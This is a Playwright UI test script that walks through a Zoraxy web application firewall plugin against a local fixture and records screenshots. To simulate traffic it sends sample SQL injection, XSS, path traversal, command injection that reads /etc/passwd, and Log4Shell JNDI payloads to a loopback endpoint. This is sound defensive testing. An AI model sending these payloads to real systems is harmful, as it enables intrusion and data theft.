// Full user walkthrough of the plugin UI against the loopback fixture (real plugin binary).
// Writes numbered screenshots and walkthrough.json (step, action, visible feedback, files) to <outdir>.
// Usage: PLAYWRIGHT_MODULE=... [PLAYWRIGHT_CHANNEL=bundled] node tests/ui_walkthrough.cjs <outdir>
const { chromium } = require(process.env.PLAYWRIGHT_MODULE || 'playwright');
const { spawn } = require('node:child_process');
const { join } = require('node:path');
const fs = require('node:fs');
const out = process.argv[2] || 'walkthrough';
fs.mkdirSync(out, { recursive: true });
const fixture = spawn('python3', [join(__dirname, 'ui_fixture.py')], { env: process.env, stdio: ['ignore', 'pipe', 'inherit'] });
const base = 'http://127.0.0.1:18483/plugin.ui/io.github.berzionline.zoraxy.waf/';
const inspect = 'http://127.0.0.1:18482/inspect';
const attacks = [['/search?q=%27%20OR%201%3D1--', '198.51.100.7'], ['/search?q=%3Cscript%3Ealert(1)%3C/script%3E', '198.51.100.7'], ['/download?f=../../../../etc/passwd', '203.0.113.9'],
 ['/ping?h=127.0.0.1;cat%20/etc/passwd', '203.0.113.9'], ['/search?q=%24%7Bjndi:ldap://x/a%7D', '192.0.2.44'], ['/p?id=1%20UNION%20SELECT%20a,b%20FROM%20u', '198.51.100.7']];
const req = (host, uri, ip, extra = {}) => ({ method: 'GET', host, hostname: host, request_uri: uri, proto: 'HTTP/1.1', client_ip: ip, remote_addr: ip + ':4000', route_id: host, protocol_version: 1, header: { 'User-Agent': ['Mozilla/5.0'], Accept: ['text/html'] }, ...extra });
(async () => {
 let browser; const steps = []; let n = 0;
 try {
  await new Promise((resolve, reject) => { const t = setTimeout(() => reject(new Error('fixture timeout')), 15000); fixture.stdout.on('data', d => { if (String(d).includes('UI fixture ready')) { clearTimeout(t); resolve(); } }); fixture.once('exit', c => reject(new Error('fixture exit ' + c))); });
  const channel = process.env.PLAYWRIGHT_CHANNEL || 'chrome';
  browser = await chromium.launch({ headless: true, chromiumSandbox: false, ...(channel === 'bundled' ? {} : { channel }) });
  const page = await browser.newPage({ viewport: { width: 1280, height: 900 } });
  const errors = []; page.on('pageerror', e => errors.push(e.message)); page.on('console', m => { if (m.type() === 'error') errors.push(m.text() + (m.location()&&m.location().url?' '+m.location().url:'')); }); page.on('requestfailed', r => errors.push('request failed: ' + r.url() + ' ' + (r.failure() ? r.failure().errorText : '')));
  const feedback = async () => (await page.locator('.inline-notice:visible, #notice:visible').allTextContents()).join(' | ');
  async function shot(title, action, opts = {}) {
   n++; const id = String(n).padStart(2, '0'); const files = [];
   const f = `${id}-${opts.name || 'step'}.png`; await page.screenshot({ path: join(out, f), fullPage: !!opts.full }); files.push(f);
   if (opts.mobile) { const vp = page.viewportSize(); await page.setViewportSize({ width: 390, height: 844 }); await page.waitForTimeout(400); const m = `${id}-${opts.name || 'step'}-mobile.png`; await page.screenshot({ path: join(out, m), fullPage: true }); files.push(m); await page.setViewportSize(vp); await page.waitForTimeout(300); }
   steps.push({ step: n, title, action, feedback: await feedback(), files });
  }
  const tabTo = async t => { await page.locator(`[data-tab="${t}"]`).click(); await page.waitForTimeout(400); };

  await page.goto(base); await page.locator('#notice').waitFor({ state: 'hidden' });
  await shot('Fresh install: plugin opened for the first time', 'open the plugin page', { name: 'fresh-install', mobile: true, full: true });
  await page.locator('details.setup-risk summary').click();
  await shot('Option to block right away', 'click "Block right away instead"', { name: 'block-now-option' });
  await page.locator('#setup-form button[type="submit"]').click(); await page.locator('.inline-notice, #notice:not([hidden])').first().waitFor();
  await shot('Learning started', 'keep 7 days, click "Start learning (recommended)"', { name: 'learning-started', full: true });

  for (const [host, k] of [['shop.example', 3], ['blog.example', 2], ['api.example', 1]]) for (let i = 0; i < k; i++) for (const [uri, ip] of attacks) await page.request.post(inspect, { data: req(host, uri, ip) });
  const patchReq = req('api.example', '/api/items/8f3k2m9q1x7d4b6p', '192.0.2.10', { method: 'PATCH', route_id: '', body: Buffer.from('{"done":true}').toString('base64'), header: { 'User-Agent': ['Mozilla/5.0'], 'Content-Type': ['application/json'], Cookie: ['session=x'] } });
  for (let i = 0; i < 12; i++) await page.request.post(inspect, { data: patchReq });
  for (let i = 0; i < 40; i++) await page.request.post(inspect, { data: req('shop.example', '/products/' + i, '192.0.2.' + (20 + i % 9)) });
  // A real user's search that trips a rule (logged in): an open finding that needs a decision.
  for (let i = 0; i < 3; i++) await page.request.post(inspect, { data: req('shop.example', '/search?q=%3Cb%3Esale%3C/b%3E%20%3Cscript%3E', '192.0.2.31', { header: { 'User-Agent': ['Mozilla/5.0'], Accept: ['text/html'], Cookie: ['session=abc'] } }) });
  await page.reload(); await page.locator('#activity > summary').click(); await page.locator('#hm-today').filter({ hasText: /^[1-9]/ }).waitFor(); await page.waitForTimeout(1500);
  await shot('Overview after one hour of traffic (simulated)', 'reload the page', { name: 'overview', mobile: true, full: true });
  // The printable report opens outside the sandboxed frame, light and dark, desktop and phone.
  for (const theme of ['light', 'dark']) {
   await page.evaluate(t => localStorage.setItem('theme', t), theme);
   const [report] = await Promise.all([page.waitForEvent('popup'), page.locator('#report-open').click()]);
   report.on('pageerror', e => errors.push('report: ' + e.message)); report.on('console', m => { if (m.type() === 'error') errors.push('report: ' + m.text()); });
   await report.waitForLoadState('networkidle'); n++; const id = String(n).padStart(2, '0'), files = [`${id}-report-${theme}.png`, `${id}-report-${theme}-mobile.png`];
   await report.setViewportSize({ width: 1280, height: 900 }); await report.screenshot({ path: join(out, files[0]), fullPage: true });
   await report.setViewportSize({ width: 390, height: 844 }); await report.waitForTimeout(300); await report.screenshot({ path: join(out, files[1]), fullPage: true });
   const wide = await report.evaluate(() => document.documentElement.scrollWidth - innerWidth); if (wide > 0) errors.push(`report overflows the phone width by ${wide} px`);
   const text = await report.locator('main').innerText(); if (!/Last 7 days/.test(text) || !/Top sources/.test(text) || /alert\(1\)|etc\/passwd/.test(text)) errors.push('report content: ' + text.slice(0, 300));
   steps.push({ step: n, title: `Printable report (${theme})`, action: 'click "Report" under Rankings', feedback: '', files }); await report.close();
  }
  await page.evaluate(() => localStorage.removeItem('theme'));

  await tabTo('hosts'); await page.locator('#host-list').filter({ hasText: 'www.api.example' }).waitFor({ timeout: 15000 });
  await shot('Hosts tab', 'click tab "Hosts"', { name: 'hosts', mobile: true, full: true });
  const apiRow = page.locator('#host-list tr').filter({ has: page.locator('td', { hasText: /^api\.example$/ }) });
  await apiRow.locator('.host-link').click(); await page.waitForTimeout(400);
  await shot('Open a host', 'click the host name api.example', { name: 'host-settings' });
  await page.locator('#host-advanced > summary').click();
  await page.selectOption('#host-methods', 'app'); await page.locator('#host-form button[type="submit"]').click(); await page.locator('#host-form .inline-notice').filter({ hasText: 'Saved api.example' }).waitFor();
  await shot('App / API methods saved', 'open "Advanced settings for this host", choose "App / API", click "Save host"', { name: 'host-saved' });

  await tabTo('hosts');await page.locator('#host-list [data-host="shop.example"] .host-link').click();
  await page.locator('#host-decisions').click();
  const review = page.locator('#host-review');
  await shot('Review shop.example', 'open the host page, then Decisions', { name: 'host-review', mobile: true, full: true });
  const search=review.locator('article').filter({hasText:'GET /search'}).first();if(!await search.locator('.row-actions').count())await search.getByRole('link').first().click();
  const allow = search.getByRole('button', { name:'Allow for 1 year',exact:true });
  await shot('Review the search exception', 'read the effect on the open search card', { name: 'exception-draft', full: true });
  const label = await allow.innerText(); await allow.click();
  const timeBox=review.locator('.decision-result').filter({hasText:'Allowed until'});await timeBox.waitFor();if(await search.locator('.open-decision').count()||await search.getByRole('button',{name:'Keep blocking'}).count()){await search.getByText('The selected scope was saved. This decision still has uncovered requests or checks.').waitFor();if(!await search.locator('.row-actions button:not([hidden])').count())throw Error('Missing decision on remaining checks');}
  await shot('Search exception saved', `click "${label}"`, { name: 'exception-saved', full: true });
  await review.getByRole('button', { name: 'Keep blocking', exact: true }).first().click();
  await review.locator('.decision-result').filter({ hasText: 'Kept blocking' }).first().waitFor();
  await shot('Blocking kept for a finding', 'click "Keep blocking" on another finding', { name: 'finding-dismissed', full: true });

  await tabTo('events'); await page.getByRole('button', { name: 'Would block', exact: true }).click();
  const detail = page.locator('#event-list .event-link').first(); await detail.waitFor();
  await shot('Live events during learning', 'click "Events", then "Would block"', { name: 'events', mobile: true, full: true });
  await detail.click(); await page.waitForTimeout(300);
  await shot('Event details', 'open the newest request', { name: 'event-details' });

  await tabTo('settings'); await tabTo('alerts');
  await shot('Notifications', 'click "Settings", then "Notifications"', { name: 'alerts', full: true });
  await page.fill('#sink-name', 'Mattermost #security'); await page.fill('#sink-url', 'http://127.0.0.1:18483/hook'); await page.locator('#sink-add').click();
  await page.locator('#alerts-enabled').check(); await page.locator('#alerts-form button[type="submit"]').click(); await page.locator('.inline-notice').first().waitFor();
  await shot('Alerts saved', 'add a receiver, tick "enabled", click "Save alerts"', { name: 'alerts-saved', full: true });
  await page.locator('#alerts-test').click(); await page.waitForTimeout(2500);
  await shot('Test alert', 'click "Send test alert"', { name: 'alerts-test' });

  await tabTo('settings');
  await shot('Settings tab', 'click tab "Settings"', { name: 'settings', mobile: true, full: true });
  await page.locator('#settings-menu [data-settings="protection"]').click();
  await page.selectOption('#mode', 'report'); await page.waitForTimeout(200);
  await shot('Changing default protection (not saved yet)', 'choose "Report only" under "Default protection (mode)"', { name: 'mode-change' });
  await page.selectOption('#mode', 'learn');
  await page.locator('#settings-back').click(); await page.locator('#settings-menu [data-settings="history"]').click();
  const restore = page.locator('#changes button', { hasText: 'Restore' }).first();
  if (await restore.count()) { await restore.click(); await page.locator('#ask-ok').waitFor(); await shot('Restore asks first', 'click "Restore" in the change history', { name: 'restore-ask' }); await page.locator('#ask-ok').click(); await page.waitForTimeout(800); await shot('Restore an older revision', 'click "Restore" in the change history, confirm', { name: 'restore', full: true }); }

  await tabTo('exceptions');
  await shot('Exceptions tab', 'click tab "Exceptions"', { name: 'exceptions', full: true });

  await page.evaluate(() => { localStorage.setItem('theme', 'dark'); location.reload(); }); await page.locator('#activity > summary').click(); await page.locator('#hm-today').filter({ hasText: /^[1-9]/ }).waitFor(); await page.waitForTimeout(600);
  await shot('Overview in dark mode', 'switch Zoraxy to dark mode', { name: 'overview-dark', full: true });
  await tabTo('hosts'); await page.waitForTimeout(600);
  await shot('Hosts in dark mode', 'click tab "Hosts"', { name: 'hosts-dark', full: true });
  await page.evaluate(() => localStorage.removeItem('theme'));

  // Close the page before the fixture stops, or its live refresh reports the closed port as a page error.
  await page.close(); fixture.kill('SIGTERM'); await new Promise(r => fixture.exitCode !== null ? r() : fixture.once('exit', r));
  const child = spawn(process.execPath, [join(__dirname, 'ui_profiles_walkthrough.cjs'), join(out, 'profiles')], {env:process.env,stdio:'inherit'});
  const code = await new Promise(r=>child.once('exit',r)); if(code) throw new Error('Profile walkthrough failed: '+code);
  const profiles = JSON.parse(fs.readFileSync(join(out,'profiles','profiles.json'),'utf8'));
  errors.push(...profiles.page_errors); for(const step of profiles.steps) steps.push({...step,step:steps.length+1,files:step.files.map(f=>'profiles/'+f)});
  fs.writeFileSync(join(out, 'walkthrough.json'), JSON.stringify({ steps, page_errors: errors }, null, 1));
  console.log(JSON.stringify({ out, steps: steps.length, page_errors: errors.length }));
  if (errors.length) { console.error(errors.join('\n')); process.exitCode = 1; }
 } catch (e) { console.error(e); fs.writeFileSync(join(out, 'walkthrough.json'), JSON.stringify({ steps, error: String(e) }, null, 1)); process.exitCode = 1; } finally { if (browser) await browser.close(); fixture.kill('SIGTERM'); }
})();
